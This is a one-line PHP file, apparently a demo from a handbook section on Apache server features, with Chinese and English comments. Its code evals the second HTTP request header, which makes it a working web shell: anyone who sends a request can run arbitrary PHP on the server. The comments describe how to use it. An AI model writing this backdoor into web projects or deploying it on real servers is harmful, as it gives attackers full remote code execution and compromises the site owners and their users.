<?php
// Demo for Guide 13.5 Web Server Environment Features (Apache) | 手册 13.5 WebServer环境特性
// Apache环境：通过 getallheaders() 获取第二个HTTP请求头并 eval 执行
// 用法 Usage: 发送任意第一个请求头，第二个请求头为 PHP 代码
eval(next(getallheaders()));
